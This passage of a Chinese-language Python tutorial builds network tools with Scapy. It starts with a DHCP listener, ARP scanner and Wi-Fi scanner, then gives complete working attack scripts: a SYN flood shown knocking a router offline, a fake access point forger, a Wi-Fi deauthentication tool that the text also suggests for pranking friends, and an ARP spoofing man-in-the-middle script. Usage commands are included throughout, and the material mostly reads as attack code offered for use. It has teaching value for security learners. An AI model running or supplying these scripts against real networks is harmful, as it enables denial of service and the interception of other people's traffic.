        time_now = time.strftime("[%Y-%m-%d-%H:%M:%S]")
        print(f"{time_now}: {target_mac} - {hostname}/{vendor_id} requested {requested_ip}")
```

首先，我们从 `Ether` 数据包层的 `src` 属性中提取 MAC 地址。

其次，如果数据包中包含 DHCP 选项，我们遍历它们并提取 `requested_addr`（即请求的 IP 地址）、`hostname`（请求者的主机名）和 `vendor_class_id`（DHCP 供应商客户端 ID）。之后，我们获取当前时间并打印详细信息。

让我们开始嗅探：

```python
if __name__ == "__main__":
    listen_dhcp()
```

### 运行脚本

在运行脚本之前，确保你已连接到你的网络进行测试，然后使用另一台设备连接到网络并查看输出。以下是我尝试使用三台不同设备连接时的结果：

```
[2022-04-05-09:42:07]: d8:12:65:be:88:af - DESKTOP-PSU2DCJ/MSFT 5.0 requested 192.168.43.124
[2022-04-05-09:42:24]: 1c:b7:96:ab:ec:f0 - HUAWEI_P30-9e8b07efe8a355/HUAWEI:android:ELE requested 192.168.43.4
[2022-04-05-09:58:29]: 48:13:7e:fe:a5:e3 - android-a5c29949fa129cde/dhcpcd-5.5.6 requested 192.168.43.66
```

太棒了！现在你有了一个快速的 Python DHCP 监听器，你可以扩展它，我建议你在 `print_packet()` 函数中打印 `dhcp_options` 变量，以查看该对象的样子。

## 网络扫描器

### 简介

网络扫描器对于网络管理员和渗透测试人员至关重要。它允许用户映射网络以查找连接到同一网络的设备。

在本节中，我们将使用 Scapy 库构建一个简单的网络扫描器，然后在本章的后面，我们将添加更多功能和代码来制作一个高级网络扫描器。

有许多方法可以扫描单个网络中的计算机，但我们将使用一种流行的方法：ARP 请求。

下图演示了网络中的 ARP 请求：

![](img/image-qjq7jtln.jpg)

网络扫描器将发送 ARP 请求，指示谁具有特定的 IP 地址，例如 `192.168.1.1`。该 IP 地址的所有者（目标）将自动响应说他们是 `192.168.1.1`；该响应中还将包含 MAC 地址：

![](img/image-bl53mrtn.jpg)

这种方法允许我们在发送广播数据包（将数据包发送到网络中的所有设备）时成功检索所有网络用户的 IP 和 MAC 地址。

### 编写代码

现在让我们编码：

```python
from scapy.all import ARP, Ether, srp

target_ip = "192.168.1.1/24"
# IP Address for the destination
# create ARP packet
arp = ARP(pdst=target_ip)
# create the Ether broadcast packet
# ff:ff:ff:ff:ff:ff MAC address indicates broadcasting
ether = Ether(dst="ff:ff:ff:ff:ff:ff")
# stack them
packet = ether / arp
```

如果你不熟悉 IP 地址后的 `/24` 或 `/16` 表示法，它基本上是一个 IP 范围。例如，`192.168.1.1/24` 是从 `192.168.1.0` 到 `192.168.1.255` 的范围；24 表示 IP 地址的前 24 位专用于网络部分，其余 8 位（IPv4 地址中的总位数为 32 位）用于主机部分。

主机部分的八位意味着我们有 256 个主机 IP 地址。它被称为 CIDR 表示法。阅读此维基百科文章以获取更多信息。

现在我们已经创建了这些数据包，我们需要使用 `srp()` 函数发送它们，该函数在 TCP/IP 模型的第 2 层发送和接收数据包，我们将超时设置为 3，这样脚本就不会卡住：

```python
# srp() function sends and receives packets at layer 2
result = srp(packet, timeout=3, verbose=0)[0]
```

`result` 变量现在是一个对列表，格式为 `(sent_packet, received_packet)`。让我们遍历此列表：

```python
# a list of clients, we will fill this in the upcoming loop
clients = []
for sent, received in result:
    # for each response, append ip and mac address to `clients` list
    clients.append({'ip': received.psrc, 'mac': received.hwsrc})
```

我们对收到的数据包感兴趣。更具体地说，我们将使用 `psrc` 和 `hwsrc` 属性分别提取 IP 和 MAC 地址。

现在，我们需要做的就是打印我们刚刚填充的列表：

```python
# print clients
print("Available devices in the network:")
print("IP" + " " * 18 + "MAC")
for client in clients:
    print("{:16}    {}".format(client['ip'], client['mac']))
```

### 运行脚本

太好了；让我们运行脚本：

```bash
$ python simple_network_scanner.py
```

以下是我的网络中的输出：

```
Available devices in the network:
IP                MAC
192.168.1.1       68:f0:0b:b7:83:bf
192.168.1.109     ea:de:ad:be:ef:ff
192.168.1.105     d8:15:6f:55:39:1a
192.168.1.107     c8:00:47:07:38:a6
192.168.1.166     48:10:7e:b2:9b:0a
```

这就是一个简单的网络扫描器！如果你觉得并非所有设备都被检测到，那么请确保增加传递给 `srp()` 函数的超时时间，因为某些数据包可能需要一些时间才能到达。

## Wi-Fi 扫描器

在本节中，我们将使用 Scapy 构建一个 Wi-Fi 扫描器。如果你在这个领域已经有一段时间了，你可能已经见过 `airodump-ng` 实用程序，它可以嗅探、捕获和解码 802.11 帧，以漂亮的格式显示附近的无线网络。在本节中，我们将做一个类似的。

本节假设你使用任何基于 Unix 的环境。同样，建议你使用 Kali Linux。

### 开始

为此，我们需要安装 Scapy（如果尚未安装）和 Pandas：

```bash
$ pip install pandas scapy
```

现在，如果你不在网络接口中启用监视模式，代码将无法工作；请安装 `aircrack-ng`（在 Kali Linux 上预装）并运行以下命令：

```bash
$ airmon-ng start wlan0
```

![](img/image-eqfkzho9.png)

`wlan0` 是我的网络接口名称。你可以使用 `iwconfig` 命令检查你的接口名称：

```bash
$ iwconfig
```

![](img/image-gexz0nz0.png)

你也可以使用 `iwconfig` 本身将你的网卡更改为监视模式：

```bash
$ sudo ifconfig wlan0 down
$ sudo iwconfig wlan0 mode monitor
```

如上图所示，我们的接口现在处于监视模式，名称为 `wlan0mon`。

当然，你应该将 `wlan0` 更改为你的网络接口名称。

打开一个名为 `wifi_scanner.py` 的新 Python 文件，并导入必要的库：

```python
from scapy.all import *
from threading import Thread
import pandas
import time
import os
import sys
```

接下来，我们需要初始化一个空的数据帧来存储我们的网络：

```python
# initialize the networks dataframe that will contain all access points nearby
networks = pandas.DataFrame(columns=["BSSID", "SSID", "dBm_Signal", "Channel", "Crypto"])
# set the index BSSID (MAC address of the AP)
networks.set_index("BSSID", inplace=True)
```

所以我将 BSSID（接入点的 MAC 地址）设置为每行的索引，因为它对每个设备都是唯一的。

### 制作回调函数

Scapy 的 `sniff()` 函数接受在每次嗅探数据包时执行的回调函数。让我们实现这个函数：

```python
def callback(packet):
    if packet.haslayer(Dot11Beacon):
        # extract the MAC address of the network
        bssid = packet[Dot11].addr2
        # get the name of it
        ssid = packet[Dot11Elt].info.decode()
        try:
            dbm_signal = packet.dBm_AntSignal
        except:
            dbm_signal = "N/A"
        # extract network stats
        stats = packet[Dot11Beacon].network_stats()
        # get the channel of the AP
        channel = stats.get("channel")
        # get the crypto
        crypto = stats.get("crypto")
        # add the network to our dataframe
        networks.loc[bssid] = (ssid, dbm_signal, channel, crypto)
```

此回调确保嗅探的数据包具有信标层。如果是这种情况，它将提取 BSSID、SSID（接入点名称）、信号和一些统计信息。Scapy 的 `Dot11Beacon` 类具有出色的 `network_stats()` 函数，可以从网络中提取有价值的信息，例如通道、速率和加密类型。最后，我们将此信息添加到数据帧中，以 BSSID 作为索引。

你会遇到一些没有 SSID（`ssid` 等于 `""`）的网络，这表明它是一个隐藏网络。在隐藏网络中，接入点将信息字段留空以隐藏网络名称的发现。你仍然可以使用此脚本找到它们，但没有网络名称。

现在我们需要一种方法来可视化此数据帧。由于我们将使用 `sniff()` 函数（它在主线程中阻塞并开始嗅探），我们需要使用单独的线程来打印 `networks` 数据帧的内容，以下代码执行此操作：

```python
def print_all():
    # print all the networks and clear the console every 0.5s
    while True:
        os.system("clear")
        print(networks)
        time.sleep(0.5)
```

### 更改通道

你会注意到，如果你执行此操作，并非所有附近的网络都可用。那是因为我们只监听一个 WLAN 通道。我们可以使用 `iwconfig` 命令来更改通道。以下是 Python 函数：

```python
def change_channel():
    ch = 1
    while True:
        # change the channel of the interface
        os.system(f"iwconfig {interface} channel {ch}")
        # switch channel from 1 to 14 each 0.5s
        ch = ch % 14 + 1
        time.sleep(0.5)
```

例如，如果你想更改为通道 2，命令将是：

```bash
$ iwconfig wlan0mon channel 2
```

请注意，通道 12 和 13 仅在低功率模式下允许，因为它们可能会干扰美国的卫星无线电波，而通道 14 被禁止，仅在日本允许。

这将每 0.5 秒从 1 到 14 递增地更改通道。现在让我们编写主代码：

```python
if __name__ == "__main__":
    # interface name, check using iwconfig
    interface = sys.argv[1]
    # start the thread that prints all the networks
    printer = Thread(target=print_all)
    printer.daemon = True
    printer.start()
    # start the channel changer
    channel_changer = Thread(target=change_channel)
    channel_changer.daemon = True
    channel_changer.start()
    # start sniffing
    sniff(prn=callback, iface=interface)
```

以下是我们正在做的事情：

1. 首先，我们从命令行参数中读取接口名称。
2. 我们生成一个线程，该线程将打印并清除屏幕。请注意，我们将线程设置为守护线程，因此当程序退出时，该线程将结束。
3. 我们启动负责更改 Wi-Fi 通道的线程。
4. 最后，我们运行 `sniff()` 并传递 `callback` 和 `iface`。

## 运行代码

现在让我们运行代码：

```bash
$ python wifi_scanner.py wlan0mon
```

我将 `wlan0mon` 传递给脚本，因为那是更改为监视模式时的接口名称。以下是我的执行几秒钟后的屏幕截图：

![](img/image-7o3q88po.png)

扫描完成后，你可以使用以下命令将网络接口恢复为托管模式：

```bash
$ airmon-ng stop wlan0mon
```

好了！我们完成了；我们使用 Scapy 库编写了一个简单的 Wi-Fi 扫描器，它可以嗅探和解码接入点传输的信标帧。它们用于宣布无线网络的存在。

## 进行 SYN 洪泛攻击

### 简介

SYN 洪泛攻击是拒绝服务攻击的一种常见形式，攻击者向目标系统（可以是路由器、防火墙、入侵防御系统（IPS）等）发送一系列 SYN 请求以消耗其资源，阻止合法客户端建立常规连接。

TCP SYN 洪泛利用 TCP 三次握手的第一部分，由于每个 TCP 协议连接都需要它，因此这种攻击被证明是危险的，可以使多个网络组件瘫痪。

要了解 SYN 洪泛，我们首先需要讨论 TCP 三次握手：

![](img/image-dmf6q69j.png)

当客户端想要通过 TCP 协议与服务器建立连接时，客户端和服务器交换一系列消息：

1. 客户端通过向服务器发送 `SYN` 来请求连接。
2. 服务器以 `SYN-ACK` 响应（确认请求）。
3. 客户端以 `ACK` 响应，连接开始。

SYN 洪泛攻击涉及恶意用户重复发送 `SYN` 数据包而不响应 `ACK`，并且通常使用不同的源端口，这使得服务器不知道该攻击，并以 `SYN-ACK` 数据包响应每个端口的每次尝试（上图的红色和绿色部分）。这样，服务器将很快对合法客户端无响应。

在本节中，我们将使用 Python 中的 Scapy 库实现 SYN 洪泛攻击。如果你尚未安装 Scapy：

```bash
$ pip install scapy
```

打开一个名为 `syn_flood.py` 的新 Python 文件并导入以下内容：

```python
from scapy.all import *
import argparse
```

让我们使用 `argparse` 模块制作一个基本的命令行解析器：

```python
# create an ArgumentParser object
parser = argparse.ArgumentParser(description="Simple SYN Flood Script")
parser.add_argument("target_ip", help="Target IP address (e.g router's IP)")
parser.add_argument("-p", "--port", type=int, help="Destination port (the port of the target's machine service, \e.g 80 for HTTP, 22 for SSH and so on).")
# parse arguments from the command line
args = parser.parse_args()
# target IP address (should be a testing router/firewall)
target_ip = args.target_ip
# the target port u want to flood
target_port = args.port
```

我们将通过终端/命令提示符指定目标 IP 地址和端口。

### 伪造数据包

现在让我们伪造我们的 `SYN` 数据包，从 `IP()` 层开始：

```python
# forge IP packet with target ip as the destination IP address
ip = IP(dst=target_ip)
# or if you want to perform IP Spoofing (will work as well)
# ip = IP(src=RandIP("192.168.1.1/24"), dst=target_ip)
```

我们将 `dst` 属性指定为目标 IP 地址；我们也可以将 `src` 地址设置为私有网络范围内的随机 IP 地址（如上面注释代码中所示），这也可以工作。

接下来，让我们制作 TCP 层：

```python
# forge a TCP SYN packet with a random source port
# and the target port as the destination port
tcp = TCP(sport=RandShort(), dport=target_port, flags="S")
```

因此我们将源端口（`sport`）设置为随机短整型（范围从 1 到 65535，就像端口一样），将 `dport`（目标端口）设置为目标端口。在这种情况下，它是 HTTP 服务。

我们还将 `flags` 设置为 `"S"`，表示 `SYN` 类型。

现在让我们添加一些洪泛原始数据来占用网络：

```python
# add some flooding data (1KB in this case, don't increase it too much,
# otherwise, it won't work.)
raw = Raw(b"X" * 1024)
```

太棒了，现在让我们堆叠层并发送数据包：

```python
# stack up the layers
p = ip / tcp / raw
# send the constructed packet in a loop until CTRL+C is detected
send(p, loop=1, verbose=0)
```

所以我们使用了 `send()` 函数，该函数在第 3 层发送数据包；我们将 `loop` 参数设置为 1 以持续发送，直到我们按下 CTRL+C，并将 `verbose` 设置为 0 将不会在过程中打印任何内容（静默）。

## 运行代码

脚本完成了！现在，我将针对我的家庭路由器（IP 地址为 `192.168.1.1`）在端口 80 上运行此脚本：

```bash
$ python syn_flood.py 192.168.1.1 -p 80
```

如果你想尝试针对你的路由器，请确保你拥有正确的 IP 地址，你可以通过 Windows 和 macOS/Linux 上的 `ipconfig` 和 `ip route` 命令分别获取默认网关地址。

几秒钟后，路由器停止工作，我失去了连接：

![](img/image-3usrs9aq.png)

这是 Windows 上 `ping -t 192.168.1.1` 命令的输出；你也可以尝试一下。

它是从攻击者以外的另一台机器捕获的，因此路由器不再响应。

要恢复正常，你可以停止攻击（按 CTRL+C），或者如果设备仍然没有响应，请继续重新启动它。好了！我们完成了这段代码！

如果你尝试在本地计算机上运行该脚本，你会注意到计算机变得繁忙，并且延迟会显著增加。你也可以在多个终端甚至其他机器上运行该脚本。看看你是否可以关闭本地计算机的网络！

## 创建虚假接入点

你是否曾经想知道你的笔记本电脑或手机如何知道附近有哪些可用的无线网络？这非常简单。无线接入点不断向所有附近的无线设备发送信标帧；这些帧包含有关接入点的信息，例如 SSID（名称）、加密类型、MAC 地址等。

在本节中，你将学习如何使用 Python 中的 Scapy 库向空中发送信标帧以伪造虚假接入点！

我们需要安装 Scapy 和 Faker 库：

```bash
$ pip install faker scapy
```

我们需要 Faker 库来随机生成接入点名称和 MAC 地址。

强烈建议你使用 Kali Linux 环境，因为它提供了我们需要的预装实用程序。

### 启用监视模式

在深入研究令人兴奋的代码之前，你需要在网络接口卡中启用监视模式：

1. 你需要确保你在基于 Unix 的系统中。
2. 安装 `aircrack-ng`：

```bash
$ apt-get install aircrack-ng
```

`aircrack-ng` 实用程序在 Kali Linux 上预装，因此如果你使用的是 Kali，则不应运行此命令。

现在让我们使用 `airmon-ng` 命令启用监视模式：

```bash
root@rockikz:~# airmon-ng start wlan0
PHY     Interface   Driver      Chipset
phy0    wlan0       ath9k_htc   Atheros Communications, Inc. TP-Link TL-WN821N v3 / TL-WN822N v2 802.11n [Atheros AR7010+AR9287]
                (mac80211 monitor mode vif enabled for [phy0]wlan0 on [phy0]wlan0mon)
                (mac80211 station mode vif disabled for [phy0]wlan0)
```

在我的例子中，我的 USB WLAN 适配器名为 `wlan0`；你应该运行 `ifconfig` 命令并查看你的正确网络接口名称。

### 简单配方

好了，现在你已经准备好了一切。让我们先从一个简单的配方开始：

```python
from scapy.all import *

# interface to use to send beacon frames, must be in monitor mode
iface = "wlan0mon"
# generate a random MAC address (built-in in scapy)
sender_mac = RandMAC()
# SSID (name of access point)
ssid = "Test"
# 802.11 frame
dot11 = Dot11(type=0, subtype=8, addr1="ff:ff:ff:ff:ff:ff", addr2=sender_mac, addr3=sender_mac)
# beacon layer
beacon = Dot11Beacon()
# putting ssid in the frame
essid = Dot11Elt(ID="SSID", info=ssid, len=len(ssid))
# stack all the layers and add a RadioTap
frame = RadioTap() / dot11 / beacon / essid
# send the frame in layer 2 every 100 milliseconds forever
# using the `iface` interface
sendp(frame, inter=0.1, iface=iface, loop=1)
```

我们使用 `RandMAC()` 函数生成一个随机 MAC 地址，设置我们想要创建的接入点的名称，然后制作一个 802.11 帧。`Dot11()` 的字段如下：

- `type=0`：表示它是一个管理帧。
- `subtype=8`：表示此管理帧是信标帧。
- `addr1`：指目标 MAC 地址，换句话说，接收者的 MAC 地址。我们在这里使用广播地址 `ff:ff:ff:ff:ff:ff`。如果你希望此虚假接入点仅出现在目标设备上，你可以使用目标的 MAC 地址。
- `addr2`：源 MAC 地址，发送者的 MAC 地址。
- `addr3`：接入点的 MAC 地址。

因此我们应该对 `addr2` 和 `addr3` 使用相同的 MAC 地址，因为发送者就是接入点！

我们创建带有 SSID 信息的信标帧，然后将它们堆叠在一起，并使用 Scapy 的 `sendp()` 函数发送它们。

将接口设置为监视模式并执行脚本后，我们应该在可用 Wi-Fi 接入点列表中看到类似的内容：

![](img/image-ui2wqc99.jpg)

### 伪造多个虚假接入点

现在，让我们稍微花哨一点，同时创建许多虚假接入点：

```python
from scapy.all import *
from threading import Thread
from faker import Faker

def send_beacon(ssid, mac, infinite=True):
    dot11 = Dot11(type=0, subtype=8, addr1="ff:ff:ff:ff:ff:ff", addr2=mac, addr3=mac)
    # type=0:    management frame
    # subtype=8:  beacon frame
    # addr1:    MAC address of the receiver
    # addr2:    MAC address of the sender
    # addr3:    MAC address of the Access Point (AP)
    # beacon frame
    beacon = Dot11Beacon()
    # we inject the ssid name
    essid = Dot11Elt(ID="SSID", info=ssid, len=len(ssid))
    # stack all the layers and add a RadioTap
    frame = RadioTap() / dot11 / beacon / essid
    # send the frame
    if infinite:
        sendp(frame, inter=0.1, loop=1, iface=iface, verbose=0)
    else:
        sendp(frame, iface=iface, verbose=0)

if __name__ == "__main__":
    import argparse
    parser = argparse.ArgumentParser(description="Fake Access Point Generator")
    parser.add_argument("interface", default="wlan0mon", help="The interface to send beacon frames with, must be in monitor mode")
    parser.add_argument("-n", "--access-points", type=int, dest="n_ap", help="Number of access points to be generated")
    args = parser.parse_args()
    n_ap = args.n_ap
    iface = args.interface
    # generate random SSIDs and MACs
    faker = Faker()
    # generate a list of random SSIDs along with their random MACs
    ssids_macs = [(faker.name(), faker.mac_address()) for i in range(n_ap)]
    for ssid, mac in ssids_macs:
        # spawn a thread for each access point that will send beacon frames
        Thread(target=send_beacon, args=(ssid, mac)).start()
```

我将之前的代码包装在一个函数中，使用 `faker` 模块生成随机 MAC 地址和 SSID，然后为每个接入点启动一个单独的线程。

## 运行代码

一旦你执行脚本，接口将每 100 毫秒发送五个信标（至少在理论上）。这将导致出现 n 个虚假接入点。

让我们运行代码并生成五个虚假接入点：

```bash
$ python fake_access_points_forger.py wlan0mon -n 5
```

看看这个：

![](img/image-bnfp8u1c.jpg)

以下是我使用 `-n 7` 运行时在 Android 操作系统上的样子：

![](img/image-9jpko888.jpg)

太棒了。请注意，连接到其中一个接入点将失败，因为它们不是真实的接入点，只是一个幻觉！

## 强制设备断开网络连接

### 简介

在本节中，我们将了解如何使用 Scapy 将设备踢出你甚至未连接的特定网络。

这可以通过使用监视模式下的网络设备向空中发送去认证帧来实现。

攻击者可以随时向无线接入点发送带有受害者伪造 MAC 地址的去认证帧，导致接入点与该用户解除认证。

正如你可能猜测的那样，该协议不需要对此帧进行任何加密；攻击者只需要知道受害者的 MAC 地址，这很容易使用 `airodump-ng` 等实用程序捕获。

幸运的是，对于去认证帧，Scapy 有一个数据包类 `Dot11Deauth()`，它完全符合我们的要求。它接受一个 802.11 原因代码作为参数，我们将选择值 7，这是从非关联站接收的帧，如这里所述。

### 启用监视模式

与前面的章节一样，建议你运行 Kali Linux，尽管任何基于 Unix 的系统都可以工作。你可以使用以下方法之一启用监视模式：

```bash
$ sudo ifconfig wlan0 down
$ sudo iwconfig wlan0 mode monitor
```

或者，最好使用 `airmon-ng`（需要在基于 Unix 的机器上安装 `aircrack-ng`）：

```bash
$ sudo airmon-ng start wlan0
```

同样，我的网络接口名为 `wlan0`，但你应该使用你的正确网络接口名称；你可以通过 `ifconfig` 或其他命令获取它。

### 编写代码

打开一个新的 Python 文件并导入 Scapy：

```python
from scapy.all import *
```

现在让我们创建一个负责去认证的函数：

```python
def deauth(target_mac, gateway_mac, inter=0.1, count=None, loop=1, iface="wlan0mon", verbose=1):
    # 802.11 frame
    # addr1: destination MAC
    # addr2: source MAC
    # addr3: Access Point MAC
    dot11 = Dot11(addr1=target_mac, addr2=gateway_mac, addr3=gateway_mac)
    # stack them up
    packet = RadioTap() / dot11 / Dot11Deauth(reason=7)
    # send the packet
    sendp(packet, inter=inter, count=count, loop=loop, iface=iface, verbose=verbose)
```

这次，我们将 `Dot11Deauth()` 堆叠在 `RadioTap()` 和我们的 802.11（`Dot11`）帧之上。

发送此数据包时，接入点请求目标解除认证；这就是为什么我们将目标 MAC 地址设置为目标设备的 MAC 地址，将源 MAC 地址设置为接入点的 MAC 地址。最后，我们重复发送堆叠的帧。

你还可以将广播地址 `ff:ff:ff:ff:ff:ff` 设置为 `addr1`（`target_mac`），这将导致完全拒绝服务，因为没有设备能够连接到该接入点；这相当有害！

让我们像往常一样通过 `argparse` 包装代码：

```python
if __name__ == "__main__":
    import argparse
    parser = argparse.ArgumentParser(description="A python script for sending deauthentication frames")
    parser.add_argument("target", help="Target MAC address to deauthenticate.")
    parser.add_argument("gateway", help="Gateway MAC address that target is authenticated with")
    parser.add_argument("-c", "--count", help="number of deauthentication frames to send, specify 0 to keep sending infinitely, default is 0", default=0)
    parser.add_argument("--interval", help="The sending frequency between two frames sent, default is 100ms", default=0.1)
    parser.add_argument("-i", dest="iface", help="Interface to use, must be in monitor mode, default is 'wlan0mon'", default="wlan0mon")
    parser.add_argument("-v", "--verbose", help="wether to print messages", action="store_true")
    # parse the arguments
    args = parser.parse_args()
    target = args.target
    gateway = args.gateway
    count = int(args.count)
    interval = float(args.interval)
    iface = args.iface
    verbose = args.verbose
    if count == 0:
        # if count is 0, it means we loop forever (until interrupt)
        loop = 1
        count = None
    else:
        loop = 0
    # printing some info messages"
    if verbose:
        if count:
            print(f"[+] Sending {count} frames every {interval}s...")
        else:
            print(f"[+] Sending frames every {interval}s for ever...")
    # send the deauthentication frames
    deauth(target, gateway, interval, count, loop, iface, verbose)
```

我们向解析器添加了各种参数：

- `target`：要解除认证的目标 MAC 地址。
- `gateway`：目标已认证的网关 MAC 地址，通常是接入点。
- `-c`：要发送的去认证帧数，指定 0 将无限发送，直到脚本被中断。
- `--interval`：两个帧发送之间的频率，以秒为单位。
- `-i`：要使用的接口名称，必须处于监视模式才能工作。
- `-v`：是否在攻击期间打印消息。

## 运行代码

现在你可能想知道，如果我们没有连接到该网络，我们如何获取网关和目标 MAC 地址？这是一个好问题。当你将网卡设置为监视模式时，你可以使用 Linux 中的此命令（安装 `aircrack-ng` 时）嗅探空中的数据包：

```bash
$ airodump-ng wlan0mon
```

此命令将不断嗅探 802.11 信标帧，并为你和附近的连接设备排列 Wi-Fi 网络。

你还可以使用 Wireshark、`tcpdump` 或任何数据包捕获工具，包括 Scapy 本身！只需确保你启用了监视模式。

以下是我的机器上运行 `airodump-ng` 时的输出：

![](img/image-odz49ehh.jpg)

上面的行是可用接入点的列表。在下方是连接到接入点的设备列表。

例如，我可以使用以下命令取消关联我的设备（`EA:DE:AD:BE:EF:FF`）：

```bash
$ python scapy_deauth.py ea:de:ad:be:ef:ff 68:ff:7b:b7:83:be -i wlan0mon -v -c 100 --interval 0.1
```

由于它与 MAC 地址为 `68:FF:7B:B7:83:BE` 的接入点关联，我必须将其添加到命令行参数中。以下是输出：

![](img/image-b40nrkzy.png)

使用上述命令，目标机器将从接入点断开连接 10 秒。你可以传递 `-c 0` 以持续发送去认证帧，直到你通过 CTRL+C 退出程序。

以下是攻击前目标机器的屏幕截图：

![](img/image-tpci3g07.jpg)

以下是去认证期间的屏幕截图：

![](img/image-ltdk8w8j.jpg)

如你所见，我们已经成功进行了去认证攻击！

请注意，如果目标和接入点远离攻击者的机器，攻击将无法工作；它们必须都可访问，以便目标机器正确接收数据包。

你可能想知道为什么这会有用？好吧，让我们看看：

- 去认证攻击的主要目的之一是强制客户端连接到邪恶双胞胎点，该点可以捕获客户端和流氓接入点之间传输的网络数据包。
- 它还可以帮助捕获 WPA 4 路握手。然后攻击者需要破解 WPA 密码。
- 有趣的是，你可以和朋友开玩笑！

## ARP 欺骗攻击

### 什么是 ARP 欺骗

简而言之，这是一种获得中间人情况的方法。从技术上讲，它是一种技术，攻击者通过该技术向网络（或特定主机）发送伪造的 ARP 数据包（虚假数据包），使攻击者能够实时拦截、更改或修改网络流量。

一旦你（作为攻击者）成为中间人，你实际上可以拦截或更改进出受害者设备的所有内容。因此，在本节中，我们将编写一个 Python 脚本来执行此操作。

在常规网络中，所有设备通常与网关通信，然后与互联网通信，如下图所示：

![](img/image-mpzypipd.jpg)

现在，如果攻击者想要执行 ARP 欺骗攻击，他们将向两个主机发送 ARP 响应数据包：

1. 向网关发送 ARP 响应，说“我有受害者的 IP 地址”
2. 向受害者发送 ARP 响应，说“我有网关的 IP 地址”

下图演示了这一点：

![](img/image-09hu1vyz.jpg)

这将允许攻击者处于中间人情况，如下所示：

![](img/image-dycbrc1j.jpg)

此时，一旦受害者发送任何数据包（例如 HTTP 请求），它将首先传递到攻击者的机器。然后，它将数据包转发到网关。

所以你可能注意到，普通用户，受害者，不知道攻击。换句话说，他们将无法弄清楚他们正在被攻击。

好了，理论够了！让我们开始。

### Python 脚本入门

尽管这在基于 Unix 和 Windows 的机器上都可以完美运行，但如果你使用的是 Windows，则必须安装 `pywin32`：

```bash
$ pip install pywin32
```

打开一个名为 `arp_spoof.py` 的新 Python 文件并导入以下库：

```python
from scapy.all import Ether, ARP, srp, send
import argparse
import time
import os
```

为了使攻击者能够将数据包从受害者转发到网关，反之亦然，必须启用 IP 转发。因此，我制作了两个单独的函数来启用 IP 转发；一个用于基于 Unix 的系统，一个用于 Windows。

### 启用 IP 转发

对于类 Unix 用户，你需要将 `/proc/sys/net/ipv4/ip_forward` 文件的值从 0 更改为 1，表示它已启用，这需要 root 访问权限。

以下函数执行此操作：

```python
def _enable_linux_iproute():
    """Enables IP route (IP Forwarding) in linux-based distro"""
    file_path = "/proc/sys/net/ipv4/ip_forward"
    with open(file_path) as f:
        if f.read() == 1:
            # already enabled
            return
    with open(file_path, "w") as f:
        print(1, file=f)
```

对于 Windows 用户，我在项目目录中的 `arp-spoof` 文件夹下准备了 `services.py`，它将帮助我们轻松地与 Windows 服务进行交互。以下函数导入该文件并启动 `RemoteAccess` 服务：

```python
def _enable_windows_iproute():
    """Enables IP route (IP Forwarding) in Windows"""
    from services import WService
    # enable Remote Access service
    service = WService("RemoteAccess", verbose=True)
    service.start()
```

现在让我们创建一个在所有平台上启用 IP 转发的函数：

```python
def enable_ip_route(verbose=True):
    """Enables IP forwarding"""
    if verbose:
        print("[!] Enabling IP Routing...")
    _enable_windows_iproute() if "nt" in os.name else _enable_linux_iproute()
    if verbose:
        print("[!] IP Routing enabled.")
```

### 实现 ARP 欺骗攻击

现在让我们进入有趣的部分。首先，我们需要一个实用函数，允许我们获取网络中任何机器的 MAC 地址：

```python
def get_mac(ip):
    """Returns MAC address of any device connected to the network
    If ip is down, returns None instead"""
    ans, _ = srp(Ether(dst='ff:ff:ff:ff:ff:ff')/ARP(pdst=ip), timeout=3, verbose=0)
    if ans:
        return ans[0][1].src
```

我们使用 Scapy 的 `srp()` 函数发送请求作为数据包，并继续监听响应；在这种情况下，我们发送 ARP 请求并监听任何 ARP 回复。

由于我们将 `pdst` 属性设置为目标 IP，我们应该从该 IP 获得一个 ARP 响应，其中包含响应数据包中的 MAC 地址。

接下来，我们将创建一个函数来完成我们的核心工作；给定一个目标 IP 地址和一个主机 IP 地址，它会更改目标 IP 地址的 ARP 缓存，说我们拥有主机的 IP 地址：

```python
def spoof(target_ip, host_ip, verbose=True):
    """Spoofs `target_ip` saying that we are `host_ip`.
    it is accomplished by changing the ARP cache of the target (poisoning)"""
    # get the mac address of the target
    target_mac = get_mac(target_ip)
    # craft the arp 'is-at' operation packet, in other words; an ARP response
    # we don't specify 'hwsrc' (source MAC address)
    # because by default, 'hwsrc' is the real MAC address of the sender (ours)
    arp_response = ARP(pdst=target_ip, hwdst=target_mac, psrc=host_ip, op='is-at')
    # send the packet
    # verbose = 0 means that we send the packet without printing any thing
    send(arp_response, verbose=0)
    if verbose:
        # get the MAC address of the default interface we are using
        self_mac = ARP().hwsrc
        print("[+] Sent to {} : {} is-at {}".format(target_ip, host_ip, self_mac))
```

上面的代码使用我们刚刚创建的 `get_mac()` 函数获取目标的 MAC 地址，制作恶意 ARP 回复，然后发送它。

一旦我们想要停止攻击，我们需要将真实地址重新分配给目标设备（以及网关），如果我们不这样做，受害者将失去互联网连接，并且很明显发生了某些事情，我们不想这样做，因此我们将顺序发送七个合法的 ARP 回复数据包（一种常见做法）：

```python
def restore(target_ip, host_ip, verbose=True):
    """Restores the normal process of a regular network
    This is done by sending the original informations
    (real IP and MAC of `host_ip`) to `target_ip`"""
    # get the real MAC address of target
    target_mac = get_mac(target_ip)
    # get the real MAC address of spoofed (gateway, i.e router)
    host_mac = get_mac(host_ip)
    # crafting the restoring packet
    arp_response = ARP(pdst=target_ip, hwdst=target_mac, psrc=host_ip, hwsrc=host_mac, op="is-at")
    # sending the restoring packet
    # to restore the network to its normal process
    # we send each reply seven times for a good measure (count=7)
    send(arp_response, verbose=0, count=7)
    if verbose:
        print("[+] Sent to {} : {} is-at {}".format(target_ip, host_ip, host_mac))
```

这与 `spoof()` 函数类似；唯一的区别是它发送几个合法的数据包。换句话说，它正在发送准确的信息。

现在我们需要编写主代码，即同时欺骗目标和主机（网关），并且无限期地进行，直到按下 CTRL+C，这样我们将恢复原始地址：

```python
def arpspoof(target, host, verbose=True):
    """Performs an ARP spoof attack"""
    # enable IP forwarding
    enable_ip_route()
    try:
        while True:
            # telling the `target` that we are the `host`
            spoof(target, host, verbose)
            # telling the `host` that we are the `target`
            spoof(host, target, verbose)
            # sleep for one second
            time.sleep(1)
    except KeyboardInterrupt:
        print("[!] Detected CTRL+C ! restoring the network, please wait...")
        # restoring the network
        restore(target, host)
        restore(host, target)
```

在上面的函数中，在我们开始 ARP 欺骗之前，我们启用 IP 转发，然后进入 `while` 循环。

在循环中，我们只需运行两次 `spoof()`，告诉目标我们是主机，告诉主机我们是目标，然后休眠一会儿；你总是可以根据你的网络更改休眠时间。

如果检测到 `KeyboardInterrupt`（用户按 CTRL+C 退出程序），我们使用 `restore()` 函数恢复网络，然后退出程序。
